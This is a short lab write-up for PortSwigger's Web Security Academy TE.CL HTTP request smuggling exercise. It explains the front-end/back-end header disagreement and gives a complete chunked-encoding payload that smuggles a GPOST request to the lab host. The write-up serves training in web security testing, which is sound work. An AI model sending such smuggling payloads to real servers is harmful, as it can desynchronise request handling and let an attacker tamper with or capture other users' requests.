---
title: "TE.CL HTTP Request Smuggling Vulnerability | PortSwigger"
description: >-
  TE.CL HTTP Request Smuggling Vulnerability notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# TE.CL HTTP Request Smuggling Vulnerability

### HTTP Request Smuggling, Basic TE.CL Vulnerability

{% embed URL="https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl" %}

In this scenario, the application uses a frontal server and an internal server. The **back-end server does not support chunked encoding**, while the **front-end server only accepts GET and POST** methods. This behavior difference allows us to exploit a vulnerability of type **TE.CL**, where the front server interprets the query according to the  Transfer-Encoding  header, while the internal server is based on  Content-Length.

#### **Lab Objective**

Inject a query into the HTTP stream so that the next **request processed by the back-end server appears to use the `GPOST`** method, which validates the lab.

#### **Notes Importantes**

* Although the lab supports HTTP/2, the technique expected is based exclusively on mechanisms specific to **HTTP/1**. The protocol should therefore be manually modified in Burp Repeater if necessary.
* Length fields can be difficult to handle properly. The **HTTP Request Smuggler** extension available in the BApp Store facilitates this task.

#### **Example Payload Exploiting TE.CL**

In this attack, the front server interprets the message in  chunked  mode, while the back-end server calculates the end of the query via  Content-Length, allowing to enter a second query:

```http
POST / HTTP/1.1
Host: 0acf00f80484e31881442f77004300cd.web-security-academy.net
Connection: keep-alive
Transfer-Encoding: chunked
Content-Type: application/x-www-form-urlencoded
Content-Length: 4

72
GPOST / HTTP/1.1
Host: 0acf00f80484e31881442f77004300cd.web-security-academy.net
Content-Length: 20

test=test
0


```

<figure><img src="../../.gitbook/assets/{932C65B6-9E74-474F-AAE8-2D69B1E75730}.png" alt=""><figcaption></figcaption></figure>
